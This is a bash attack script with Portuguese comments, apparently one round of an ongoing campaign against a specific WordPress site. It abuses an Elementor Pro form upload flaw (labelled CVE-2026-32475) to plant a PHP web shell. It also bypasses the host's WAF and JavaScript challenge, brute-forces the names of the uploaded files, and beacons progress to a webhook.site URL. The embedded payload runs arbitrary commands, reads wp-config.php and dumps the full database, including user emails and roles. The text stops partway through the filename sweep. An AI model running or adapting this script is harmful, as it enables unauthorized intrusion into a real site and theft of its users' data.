#!/usr/bin/env bash
# canary.sh - CANARIO DECISIVO R5 (CVE-2026-32475): o "0 estrutural" (2,9M draws
# 404, 0x200) tem 3 causas candidatas ainda nao isoladas no vivo:
#   (1) O FORM MUDOU: x-php explicito do R4 morreu em "file type not allowed"
#       -> o recipe de dezembro tinha 2 truques que o canario nunca usou:
#       File([""],"") VAZIO primeiro (validate() sai antecipado = O CVE,
#       upload.php:232-297) e filename "phone.php " com ESPACO final.
#   (2) EPOCH DE ESCRITA != EPOCH DE SUBMIT: o handler grava os arquivos em
#       process_field DEPOIS do upload; a farm varreu so' os epochs de submit.
#   (3) ORACLE: probe %05x.php/ pode mentir (a varredura de dezembro nunca viu
#       um cand no webhook.site).
# R5 = LADDER (13 combos x 1 parte no idx0: descobre o que o form aceita HOJE)
#   -> TICKET (61x vencedor; fallback = recipe dezembro) -> varredura das
#   JANELAS DE ESCRITA nunca varridas (forward-first [t0-1..t0+8]; ticket =
#   span completo do POST) -> hit = 200 + body contem RVG-POC -> bateria:
#   censo ls + dump ?c= + fallback ?d=1 mysqli.
#   idx0 = ladder + ticket + [TICKET B1 B2] | idx1 = [B1 B2 M45 MG2]
#   idx2 = [B3 B4 TAILS]. Wall: 1 rodada de socorro por epoch, depois pula.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="${RVG_FORMS:-$BASE/wp-content/uploads/elementor/forms/}"
AJAX="$BASE/wp-admin/admin-ajax.php"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgcanary; mkdir -p "$OUT"
NPARTS=61
TBUDGET=7200
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/canary.log"; }
beacon(){ curl -s --max-time 8 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }
HDR=(-H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
     -H "Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7"
     -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
     -H 'sec-ch-ua-mobile: ?0' -H 'sec-ch-ua-platform: "Windows"'
     -H 'Sec-Fetch-Site: same-origin' -H 'Sec-Fetch-Mode: navigate'
     -H 'Sec-Fetch-Dest: document' -H 'Upgrade-Insecure-Requests: 1')

# payload inline = rvg_payload2.php + bloco CENSUS (scandir de __DIR__ no 1o GET)
cat > "$OUT/payload.php" <<'PEOF'
<?php
// RVG payload2 + CENSUS (canario) - marker RVG-POC2; ?c= shell; ?d= mysqli dump
header('Content-Type: text/plain; charset=utf-8');
echo "RVG-POC2 | canario | php=".PHP_VERSION."\n";
$sc=@scandir(__DIR__);
if($sc){ $ff=array_diff($sc,array('.','..')); echo "CENSUS n=".count($ff)." : ".implode(' ',$ff)."\n"; }
$df = ini_get('disable_functions');
echo "disable_functions=".($df ?: '(none)')."\n";
if (isset($_GET['c'])) { echo "--- cmd\n".(string)@shell_exec($_GET['c'].' 2>&1')."\n"; }
if (isset($_GET['d'])) {
  $root = dirname(__DIR__, 4);
  $w = @file_get_contents($root.'/wp-config.php');
  if (!$w) { echo "wp-config ILEGAL em $root\n"; exit; }
  $g = function ($k) use ($w) { return preg_match("/define\s*\(\s*'".$k"'.*?,\s*'([^']*)'/s", $w, $m) ? $m[1] : null; };
  $DBH = $g('DB_HOST'); $DBU = $g('DB_USER'); $DBP = $g('DB_PASSWORD'); $DBN = $g('DB_NAME'); $PRE = $g('table_prefix');
  echo "DB_HOST=$DBH DB_USER=$DBU DB_NAME=$DBN PREFIX=$PRE\n";
  $host='localhost'; $port=NULL; $socket=NULL;
  if($DBH){
    if(strpos($DBH,':')!==false){ list($host,$p)=explode(':',$DBH,2); $port=(int)$p; }
    elseif(substr($DBH,0,1)==='/'){ $socket=$DBH; $host=NULL; }
    else { $host=$DBH; }
  }
  $c=@new mysqli();
  if($socket){ @$c->real_connect($socket,$DBU,$DBP,$DBN,NULL,NULL,'socket'); }
  else { @$c->real_connect($host,$DBU,$DBP,$DBN,$port); }
  if($c->connect_errno){ echo "CONNECT FAIL: ".$c->connect_errno." ".$c->connect_error."\n"; exit; }
  @$c->set_charset('utf8mb4');
  echo "== TABLES ==\n";
  $rs=$c->query('SHOW TABLES'); $tables=array();
  while($row=$rs->fetch_row()){ $tables[]=$row[0]; echo $row[0]."\n"; }
  echo "== COUNTS ==\n";
  foreach($tables as $t){ $r2=$c->query('SELECT COUNT(*) FROM `'.$t.'`'); $n=$r2?$r2->fetch_row()[0]:'?'; echo $t."\t".$n."\n"; }
  echo "== USERS ==\n";
  $r3=$c->query('SELECT ID,user_login,user_email,user_registered FROM `'.$PRE."users`");
  if($r3) while($u=$r3->fetch_assoc()){ echo $u['ID']." | ".$u['user_login']." | ".$u['user_email']." | ".$u['user_registered']."\n"; }
  echo "== CAPS ==\n";
  $q="SELECT um.user_id, um.meta_value FROM `{$PRE}usermeta` um JOIN `{$PRE}users` u ON u.ID=um.user_id WHERE um.meta_key='{$PRE}capabilities'";
  $r4=$c->query($q);
  if($r4) while($cp=$r4->fetch_assoc()){ echo $cp['user_id']." => ".$cp['meta_value']."\n"; }
  echo "== DUMP ==\n";
  foreach($tables as $t){
    $r5=$c->query('SHOW CREATE TABLE `'.$t.'`');
    if($r5&&$r5->num_rows){ $scx=$r5->fetch_array(); echo "DROP TABLE IF EXISTS `".$t."`;\n".$scx[1].";\n"; }
    $r6=$c->query('SELECT * FROM `'.$t.'`');
    if(!$r6) continue;
    $fields=$r6->fetch_fields();
    while($row=$r6->fetch_assoc()){
      $vals=array();
      foreach($fields as $f2){ $v=$row[$f2->name]; $vals[]=$v===null?'NULL':"'".$c->real_escape_string((string)$v)."'"; }
      echo "INSERT INTO `".$t."` VALUES (".implode(',',$vals).");\n";
    }
  }
  echo "== END ==\n";
}
PEOF
: > "$OUT/empty.bin"   # File([""],"") do recipe de dezembro: 0 bytes, filename=""

calibpair(){
  local pi pd
  pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}index.php/")
  pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "${FORMS}deadbeef0.php/")
  echo "$pi $pd"
}

wallbreak(){
  curl -s -c "$OUT/wj3.txt" -o "$OUT/page.html" --max-time 15 -A "$UA" "$BASE/" 2>/dev/null
  unlock
  CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  [[ -z "$CJS" ]] && CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/page.html" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  MD5=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
  sleep 3
  curl -s -b "$OUT/wj3.txt" -c "$OUT/wj3.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
  local pi
  pi=$(curl -s -b "$OUT/wj3.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  log "wallbreak: page=$pi cjs=${CJS:-none}"
  [[ "$pi" == "200" ]]
}

warmup(){
  for r in $(seq 1 40); do
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E1 page=200 rodada $r"; return 0; }
    unlock; sleep 0.3
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E2 script+page=200 rodada $r"; return 0; }
    CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
    if [[ -n "$CJS" ]]; then
      MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
      curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
      pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E3 md5+page=200 rodada $r"; return 0; }
    fi
    MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E4 seq=200 rodada $r"; return 0; }
    for k in $(seq 1 12); do
      pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 12 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E5 brute=200 rodada $r k=$k"; return 0; }
    done
    (( r % 5 == 0 )) && { log "warmup: descanso 15s (rodada $r)"; sleep 15; }
    sleep 0.4
  done
  return 1
}

IDX="${1:-0}"
SPEC="${2:-}"

# --- R6 HOTSPOT mode (arg2 = "<epoch>[-b2|-cN]-<php|phpsp>"): sem POST/ladder.
# Varre UM epoch (deck 1M, TBUDGET 1500s, wall 2 rodadas) no nome mais provavel
# dos arquivos: T1+-1 dos tickets R5 (uniqid() roda no segundo do
# process_field, NAO no span do POST) ou t0 dos uploads antigos.
# phpsp = probe de nome com ESPACO final (%20): recipe "phone.php " ->
# pathinfo EXT = "php " -> o arquivo em disco carrega o espaco (upload.php
# L423-424: ext = pathinfo(name); filename = uniqid().'.'.ext).
# R7: DECKV por SUBSTRING (sufixos -b2/-cN no meio do spec nao quebram mais).
#
# --- R7 ORACLE mode (arg2 = "OTICKET"): ticket MIXTO (vazio + 30x oracleA.php
# LISO + 30x "oracleB.php " com ESPACO) em epoch CONHECIDO -> settle de nome
# + slash + dir de uma vez. Varre [T1+1, T1, T1-1] deck php (bonus; skew
# medido origin = runner+1s -> T1+1 primeiro). Dirprobe antes do POST
# (suspeita multisite: basedir pode ser uploads/sites/N; o index.php de 0B do
# probe nao e o seed de 28B do Elementor = "// Silence is golden.").
#
# --- R7E DIRPROBE mode (arg2 = "DIRPROBE"): so' dirprobe dos dirs de
# yearmonth (uploads/2026/12/elementor/forms/ etc) - se basedir tem
# yearmonth folders, o dir REAL dos uploads e' basedir . '/elementor/forms'.
if [[ "$SPEC" == "DIRPROBE" ]]; then
  # R7E-b: GET em vez de HEAD (HEAD pode ser barrado pelo hcdn); calib
  # interno separa MURO (403 em tudo) de resultado (200/404).
  log "=== DIRPROBE START ==="
  cal200=$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 -A "$UA" "$BASE/wp-content/uploads/elementor/forms/index.php/")
  cal404=$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 -A "$UA" "$BASE/wp-content/uploads/elementor/forms/deadbeef.php/")
  log "calib: existe=$cal200 ausente=$cal404"
  for d in "uploads/elementor/forms/" "uploads/sites/1/elementor/forms/" "uploads/sites/2/elementor/forms/" "uploads/sites/3/elementor/forms/" "uploads/2026/12/elementor/forms/" "uploads/2026/11/elementor/forms/" "uploads/2026/10/elementor/forms/" "uploads/2025/12/elementor/forms/"; do
    pc=$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 -A "$UA" "$BASE/wp-content/$d/index.php/")
    log "dirprobe wp-content/$d -> $pc"
  done
  log "=== DIRPROBE FECHADO ==="
  exit 0
elif [[ "$SPEC" == "OTICKET" ]]; then
  LADDER=0; WINSET="TICKET2"; TBUDGET=1800; WALLMAX=2; DECKV=php
  log "=== ORACLE TICKET START (idx=$IDX) ==="
elif [[ -n "$SPEC" ]]; then
  LADDER=0; WINSET="SPEC"; TBUDGET=6000; WALLMAX=2
  DECKV=php
  [[ "$SPEC" == *phpsp* ]] && DECKV=phpsp
  [[ "$SPEC" == *phpsn* ]] && DECKV=phpsn
  SPEC_E="${SPEC%%-*}"
  log "=== HOTSPOT START spec=$SPEC (epoch $SPEC_E, deck $DECKV) ==="
  # R7E: dirprobe EMBUTIDO (yearmonth dirs) - runners curtos sempre caem no
  # muro (403), jobs longos do pool sempre calib 200/404 -> qualquer job
  # limpo responde "qual dir tem index.php" de graca.
  for d in "uploads/elementor/forms/" "uploads/sites/1/elementor/forms/" "uploads/sites/2/elementor/forms/" "uploads/sites/3/elementor/forms/" "uploads/2026/12/elementor/forms/" "uploads/2026/11/elementor/forms/" "uploads/2026/10/elementor/forms/" "uploads/2025/12/elementor/forms/"; do
    pc=$(curl -s -o /dev/null -w '%{http_code}' --max-time 20 -A "$UA" "$BASE/wp-content/$d/index.php/")
    log "dirprobe wp-content/$d -> $pc"
  done
else
  DECKV=php; WALLMAX=1
fi

# --- R5: matriz + janelas de ESCRITA (não de submit) ------------------------
# R4 post-mortem: (1) x-php EXPLÍCITO ainda morre em "file type not allowed"
# (idx2 = 158B JSON) -> o discriminador NÃO é o MIME; (2) 400 partes -> HTML
# 1685B (WAF challenge) em vez de JSON -> canal 400-partes morto; (3) o cap
# d>8 do center-out cobriu só 5,5% do span de 341 epochs do POST 400-partes.
# A RECEITA DE DEZEMBRO (findings L13-17 + ep_src upload.php:232-297):
#   - filename "poc.php " (ESPAÇO final escapa a âncora .php$ do WAF);
#   - File([""],"") VAZIO primeiro -> UPLOAD_ERR_NO_FILE + !required ->
#     validate() sai ANTECIPADO pulando allowlist/blacklist (O CVE!);
#   - process_field grava SEM rechecar tipo -> os .php landingam.
# O canário R3/R4 nunca mandou o arquivo vazio -> o form de hoje reprueba.
# R5 = LADDER (13 combos x 1 parte: descobre o que o form aceita HOJE) +
# TICKET (61x vencedor) + varredura das JANELAS DE ESCRITA nunca varridas
# (o epoch de ESCRITA ~= t0 + upload_time, NÃO o epoch de submit — a farm
# varreu só os epochs de submit: beec/bf0/c03 = 2,9M draws, 0x200):
#   B1/B2 = uploads do sweep.html 08/dez 19:37:35/19:39:03Z (beacons up0 no
#     webhook.site: sec=6b185c7e/6b185cd7). O sweep de dezembro NUNCA varreu
#     (bug de reload: as fases phoneA/phoneB do unshift morriam em reload).
#   M45 = m4(61)+m5(1) de 08/dez 08:25Z. MG2 = mega2a(40)+mega2b(40) 15:02Z.
#   B3/B4 = órfãos v3c/v3d (10/dez 20:47Z/21:12Z). TAILS = write-bands dos
#     POSTs 400-partes do R4 (idx0 E0=6b1b28a9, idx1 E0~=6b1b2ca8).
# idx0 = ladder + ticket + [TICKET]            (controle decisivo - janela profunda)
# idx1 = B1 + B2 + M45 + MG2                    (bandas de escrita de 08/dez)
# idx2 = B3 + B4 + TAILS                        (órfãos v3 + caudas R4)
# SPEC mode (R6 hotspot): IDX="H<spec>" NAO cai neste case - ja veio configurado.
if [[ -z "$SPEC" ]]; then
case "$IDX" in
  1) LADDER=0; WINSET="B1 B2 M45 MG2";;
  2) LADDER=0; WINSET="B3 B4 TAILS";;
  *) LADDER=1; WINSET="TICKET";;
esac
fi
PHONEV="62999999999"
NPARTS=61

# janela forward-first: t0, t0+1..t0+8, t0-1 (10 epochs; escrita >= t0)
win_epochs() {
  local t=$(( 0x$1 )) v
  for v in $t $((t+1)) $((t+2)) $((t+3)) $((t+4)) $((t+5)) $((t+6)) $((t+7)) $((t+8)); do
    printf '%08x\n' "$v"
  done
  printf '%08x\n' "$((t-1))"
}
# janela do ticket: [T0-1, T1+2] (span completo do POST do ticket), forward-first
ticket_window() {
  local lo=$(( 0x$T0 - 1 )) hi=$(( 0x$T1 + 2 )) v
  for (( v=lo; v<=hi; v++ )); do printf '%08x\n' "$v"; done
}

# combos do ladder: "E:filename|type" (E: = arquivo vazio primeiro; type vazio
# = sem ;type=; o filename pode levar espaço final como no recipe de dezembro)
LADDER_COMBOS=(
  "phone.php|application/x-php"
  "phone.php |application/x-php"
  "E:phone.php|application/x-php"
  "E:phone.php |application/x-php"
  "phone.php|application/octet-stream"
  "phone.php|text/plain"
  "phone.php|image/jpeg"
  "phone.php|image/png"
  "phone.php|application/pdf"
  "phone.php|application/zip"
  "phone.php|"
  "payload.php|application/x-php"
  "phone.jpg|image/jpeg"
)

log "=== CANARY START ==="
beacon "canary-start ts=$(date -u +%s) idx=$IDX"
# calib PRIMEIRO: forms/ acessível = oracle válido (a página pode estar no muro -
# o que NÃO invalida o probe de forms/). warmup vira fallback, não porta de entrada.
read -r pi pd < <(calibpair)
log "calib: existe=$pi ausente=$pd"
if [[ "$pi" != "200" || "$pd" != "404" ]]; then
  log "calib ruim - warmup de socorro"
  if ! warmup; then log "WARMUP FALHOU - abort"; beacon "canary-dead warmup=fail"; exit 1; fi
  read -r pi pd < <(calibpair)
  log "recalib: existe=$pi ausente=$pd"
  if [[ "$pi" != "200" || "$pd" != "404" ]]; then
    wallbreak
    read -r pi pd < <(calibpair)
    log "recalib2: existe=$pi ausente=$pd"
  fi
  if [[ "$pi" != "200" || "$pd" != "404" ]]; then
    log "calib persistente ruim - abort"
    beacon "canary-dead calib=fail"
    exit 1
  fi
fi

E0=$(printf '%08x' "$(date +%s)")
log "epoch pre-ladder: $E0 (idx=$IDX)"

# --- LADDER (idx0): 13 combos x 1 parte — o que o form aceita HOJE? -----------
# R4 provou: x-php EXPLICITO morre em "file type not allowed" -> a allowlist do
# field_57eeea8 nao tem php. O recipe de dezembro (sweep.html L96-97) tinha DOIS
# truques que o canario nunca usou: (a) File([""],"") VAZIO primeiro (ep_src
# upload.php:232-297: UPLOAD_ERR_NO_FILE + !required -> validate() sai ANTECIPADO
# pulando allowlist/blacklist = O CVE) e (b) filename "phone.php " com ESPACO
# final. O ladder isola as duas variaveis + 7 MIMEs de controle; o vencedor
# vira o ticket (61x). Fallback sem vencedor = recipe dezembro completo.
post_upload(){
  # $1=filename  $2=type ("" = sem ;type=)  $3=empty-first(0/1)  $4=npartes  $5=tag
  local fn="$1" ty="$2" emp="${3:-0}" np="${4:-$NPARTS}" tag="${5:-ticket}"
  local args=() i
  if (( emp )); then
    args+=(-F "form_fields[field_57eeea8][]=@$OUT/empty.bin;filename=;type=")
  fi
  for i in $(seq 1 "$np"); do
    if [[ -n "$ty" ]]; then
      args+=(-F "form_fields[field_57eeea8][]=@$OUT/payload.php;filename=$fn;type=$ty")
    else
      args+=(-F "form_fields[field_57eeea8][]=@$OUT/payload.php;filename=$fn")
    fi
  done
  # BARRA final no AJAX: escapa a ancora .php$ do WAF (browser provou: sem
  # barra = 403 "Forbidden", com barra = 200 success:true).
  curl -s --retry 2 --retry-delay 2 -c "$OUT/wj.txt" -b "$OUT/wj.txt" --max-time 240 -A "$UA" -X POST "$AJAX/" \
    -F action=elementor_pro_forms_send_form \
    -F post_id=47 -F form_id=29ea748 -F queried_id=47 \
    -F "referer_title=Contato - Rota Verde Goias" \
    -F "form_fields[name]=Canario CVE-2026-32475 idx=$IDX $tag" \
    -F "form_fields[email]=canario@example.com.br" \
    -F "form_fields[message]=Canario decisivo R5: payload2+census+dump, epoch conhecido." \
    -F "form_fields[assunto_ouvidoria]=Elogio" \
    -F "form_fields[tipo_pessoa]=Pessoa fisica" \
    -F "form_fields[field_1c798fe]=12.345.678/0001-90" \
    -F "form_fields[field_9860879]=12.345.678/0001-90" \
    -F "form_fields[field_15bd7d3]=$PHONEV" \
    "${args[@]}" 2>/dev/null
}

# ORACLE: vazio + 30x oracleA.php (liso -> arquivo "X.php") + 30x
# "oracleB.php " (espaco -> arquivo "X.php "); ambos x-php. Mesma receita do
# ticket R5 (61 partes passou o WAF; 400 morreu em challenge HTML).
post_mixed(){
  local args=() i
  args+=(-F "form_fields[field_57eeea8][]=@$OUT/empty.bin;filename=;type=")
  for i in $(seq 1 30); do
    args+=(-F "form_fields[field_57eeea8][]=@$OUT/payload.php;filename=oracleA.php;type=application/x-php")
  done
  for i in $(seq 1 30); do
    args+=(-F "form_fields[field_57eeea8][]=@$OUT/payload.php;filename=oracleB.php ;type=application/x-php")
  done
  curl -s --retry 2 --retry-delay 2 -c "$OUT/wj.txt" -b "$OUT/wj.txt" --max-time 240 -A "$UA" -X POST "$AJAX/" \
    -F action=elementor_pro_forms_send_form \
    -F post_id=47 -F form_id=29ea748 -F queried_id=47 \
    -F "referer_title=Contato - Rota Verde Goias" \
    -F "form_fields[name]=Oracle CVE-2026-32475 idx=$IDX misto" \
    -F "form_fields[email]=canario@example.com.br" \
    -F "form_fields[message]=Oracle R7: 30A liso + 30B espaco; epochs conhecidos." \
    -F "form_fields[assunto_ouvidoria]=Elogio" \
    -F "form_fields[tipo_pessoa]=Pessoa fisica" \
    -F "form_fields[field_1c798fe]=12.345.678/0001-90" \
    -F "form_fields[field_9860879]=12.345.678/0001-90" \
    -F "form_fields[field_15bd7d3]=$PHONEV" \
    "${args[@]}" 2>/dev/null
}

LAD_FN=""; LAD_TY=""; LAD_EMP=0; LAD_I=0
run_ladder(){
  local combo fn ty emp resp i=0
  for combo in "${LADDER_COMBOS[@]}"; do
    i=$((i+1))
    emp=0; [[ "$combo" == E:* ]] && { emp=1; combo="${combo#E:}"; }
    fn="${combo%%|*}"; ty="${combo#*|}"
    resp=$(post_upload "$fn" "$ty" "$emp" 1 "ladder$i")
    printf '%s' "$resp" > "$OUT/ladder$i.json"
    if head -c 1 "$OUT/ladder$i.json" | grep -q '<'; then
      log "LADDER c=$i fn=[$fn] ty=[$ty] emp=$emp -> HTML (wall?) - retry"
      warmup || true
      resp=$(post_upload "$fn" "$ty" "$emp" 1 "ladder$i")
      printf '%s' "$resp" > "$OUT/ladder$i.json"
    fi
    if grep -q '"success":true' "$OUT/ladder$i.json" 2>/dev/null; then
      LAD_FN="$fn"; LAD_TY="$ty"; LAD_EMP="$emp"; LAD_I="$i"
      log "LADDER WINNER c=$i fn=[$fn] ty=[$ty] emp=$emp: $(head -c 120 "$OUT/ladder$i.json" | tr '\n' ' ')"
      beacon "ladder-winner idx=$IDX c=$i fn=[$fn] ty=[$ty] emp=$emp"
      return 0
    fi
    log "LADDER c=$i fn=[$fn] ty=[$ty] emp=$emp -> $(head -c 100 "$OUT/ladder$i.json" | tr '\n' ' ')"
  done
  return 1
}

if [[ "$SPEC" == "OTICKET" ]]; then

# dirprobe ANTES do POST (suspeita multisite / dir errado na campanha toda):
for d in "uploads/elementor/forms/" "uploads/sites/2/elementor/forms/" "uploads/sites/1/elementor/forms/" "uploads/sites/3/elementor/forms/"; do
  pc=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 -A "$UA" "$BASE/wp-content/$d/index.php/")
  log "dirprobe wp-content/$d -> $pc"
done

log "ticket: ORACLE misto = vazio + 30x oracleA.php (liso) + 30x 'oracleB.php ' (espaco) x x-php"
T0=$(printf '%08x' "$(date +%s)")
resp=$(post_mixed)
printf '%s' "$resp" > "$OUT/resp.json"
log "resposta ticket ($(wc -c < "$OUT/resp.json") B): $(head -c 400 "$OUT/resp.json" | tr '\n' ' ')"
if head -c 20 "$OUT/resp.json" | grep -q '<'; then
  log "resposta HTML (muro/challenge) - warmup + retry POST"
  warmup || true
  resp=$(post_mixed)
  printf '%s' "$resp" > "$OUT/resp.json"
  log "resposta-retry ($(wc -c < "$OUT/resp.json") B): $(head -c 400 "$OUT/resp.json" | tr '\n' ' ')"
fi
T1=$(printf '%08x' "$(date +%s)")
log "epoch ticket: T0=$T0 T1=$T1 (span $(( 0x$T1 - 0x$T0 ))s)"
if grep -q '"success":true' "$OUT/resp.json" 2>/dev/null; then
  log "VALIDACAO OK (success:true) - 60 oracle landed (30A liso + 30B espaco)"
  beacon "oracle-ok idx=$IDX T0=$T0 T1=$T1"
elif grep -q '"success":false' "$OUT/resp.json" 2>/dev/null; then
  log "VALIDACAO FALHOU - oracle DUD (0 arquivos) - idx=$IDX"
  beacon "oracle-dud idx=$IDX T0=$T0 T1=$T1"
else
  log "VALIDACAO DESCONHECIDA (nao-JSON) - idx=$IDX"
fi

elif [[ -z "$SPEC" ]]; then

if (( LADDER )); then
  if run_ladder; then
    WIN_FN="$LAD_FN"; WIN_TY="$LAD_TY"; WIN_EMP="$LAD_EMP"; WIN_SRC="ladder-c$LAD_I"
  else
    log "LADDER: nenhum combo passou - fallback = recipe dezembro (vazio + espaco + x-php)"
    WIN_FN="phone.php "; WIN_TY="application/x-php"; WIN_EMP=1; WIN_SRC="fallback-dezembro"
  fi
else
  WIN_FN="phone.php "; WIN_TY="application/x-php"; WIN_EMP=1; WIN_SRC="fallback-dezembro"
fi
log "ticket: fn=[$WIN_FN] ty=[$WIN_TY] emp=$WIN_EMP src=$WIN_SRC x $NPARTS partes"

T0=$(printf '%08x' "$(date +%s)")
resp=$(post_upload "$WIN_FN" "$WIN_TY" "$WIN_EMP" "$NPARTS")
printf '%s' "$resp" > "$OUT/resp.json"
log "resposta ticket ($(wc -c < "$OUT/resp.json") B): $(head -c 400 "$OUT/resp.json" | tr '\n' ' ')"
if head -c 20 "$OUT/resp.json" | grep -q '<'; then
  log "resposta HTML (muro/challenge) - warmup + retry POST"
  warmup || true
  resp=$(post_upload "$WIN_FN" "$WIN_TY" "$WIN_EMP" "$NPARTS")
  printf '%s' "$resp" > "$OUT/resp.json"
  log "resposta-retry ($(wc -c < "$OUT/resp.json") B): $(head -c 400 "$OUT/resp.json" | tr '\n' ' ')"
fi
T1=$(printf '%08x' "$(date +%s)")
log "epoch ticket: T0=$T0 T1=$T1 (span $(( 0x$T1 - 0x$T0 ))s)"
if grep -q '"success":true' "$OUT/resp.json" 2>/dev/null; then
  log "VALIDACAO OK (success:true) - arquivos devem ter landed (idx=$IDX src=$WIN_SRC)"
  beacon "ticket-ok idx=$IDX src=$WIN_SRC T0=$T0 T1=$T1"
elif grep -q '"success":false' "$OUT/resp.json" 2>/dev/null; then
  log "VALIDACAO FALHOU - ticket DUD (0 arquivos novos) - idx=$IDX src=$WIN_SRC"
  beacon "ticket-dud idx=$IDX src=$WIN_SRC T0=$T0 T1=$T1"
else
  log "VALIDACAO DESCONHECIDA - resposta nao-JSON (wall?) - idx=$IDX src=$WIN_SRC"
fi

else
  log "HOTSPOT mode: spec=$SPEC - sem POST (arquivos ja existem do R5/decembro)"
fi

# atalho: se a resposta revelar nomes, sonda direta (elimina a loteria)
NAMES=$(grep -oE '[0-9a-f]{8}[0-9a-f]{5}(-[0-9]+)?\.php' "$OUT/resp.json" | sort -u || true)
if [[ -n "$NAMES" ]]; then
  log "resposta revelou nomes - sonda direta:"
  while read -r nm; do
    [[ -z "$nm" ]] && continue
    code=$(curl -s -o "$OUT/probe.txt" -w '%{http_code}' --max-time 20 -A "$UA" "${FORMS}${nm}/")
    log "direct $nm -> $code $(head -c 80 "$OUT/probe.txt" | tr '\n' ' ')"
  done <<< "$NAMES"
fi

# --- JANELAS DE ESCRITA (R5): forward-first, nunca varridas na campanha --------
# O epoch de SUBMIT != epoch de ESCRITA: o handler grava os arquivos em
# process_field DEPOIS do upload completo (uniqid() la dentro). A farm varreu
# so' os epochs de submit (beec/bf0/c03 = 2,9M draws, 0x200). Cada janela =
# [t0-1 .. t0+8] forward-first (escrita >= t0; t0 primeiro). Ticket = span
# completo do POST [T0-1 .. T1+2]. Dedup mantem a 1a ocorrencia. Wall 1 rodada
# de socorro por epoch (sleep 120 + calib + wallbreak) depois PULA -> com
# ordem forward-first os epochs-head de cada janela (onde o arquivo nasce)
# sao varridos antes do muro.
EPOCHS=""
for w in $WINSET; do
  case "$w" in
    TICKET) for t in $(ticket_window); do EPOCHS+="$t"$'\n'; done ;;
    B1) for t in $(win_epochs 6b185c7e); do EPOCHS+="$t"$'\n'; done ;;
    B2) for t in $(win_epochs 6b185cd7); do EPOCHS+="$t"$'\n'; done ;;
    M45) for t in $(win_epochs 6b17beec); do EPOCHS+="$t"$'\n'; done
         for t in $(win_epochs 6b17beef); do EPOCHS+="$t"$'\n'; done ;;
    MG2) for t in $(win_epochs 6b181bf0); do EPOCHS+="$t"$'\n'; done
         for t in $(win_epochs 6b181c03); do EPOCHS+="$t"$'\n'; done ;;
    B3) for t in $(win_epochs 6b1b0fc4); do EPOCHS+="$t"$'\n'; done ;;
    B4) for t in $(win_epochs 6b1b1540); do EPOCHS+="$t"$'\n'; done ;;
    TAILS) for t in $(win_epochs 6b1b28a9); do EPOCHS+="$t"$'\n'; done
           for t in $(win_epochs 6b1b2ca8); do EPOCHS+="$t"$'\n'; done ;;
    SPEC) EPOCHS=$(printf '%08x\n' "$(( 0x$SPEC_E ))")$'\n' ;;
    TICKET2) for t in $(( 0x$T1 + 1 )) $(( 0x$T1 )) $(( 0x$T1 - 1 )); do EPOCHS+="$(printf '%08x\n' "$t")"$'\n'; done ;;
  esac
done
EPOCHS=$(printf '%s' "$EPOCHS" | awk 'NF && !seen[$0]++')
NE=$(grep -c . <<< "$EPOCHS")
BUDGET=$(( TBUDGET / NE ))
(( BUDGET < 150 )) && BUDGET=150
log "janelas [$WINSET] -> $NE epochs (budget ${BUDGET}s/epoch, teto ${TBUDGET}s): $(tr '\n' ' ' <<< "$EPOCHS")"

hitUrl=""
t0=$(date +%s)
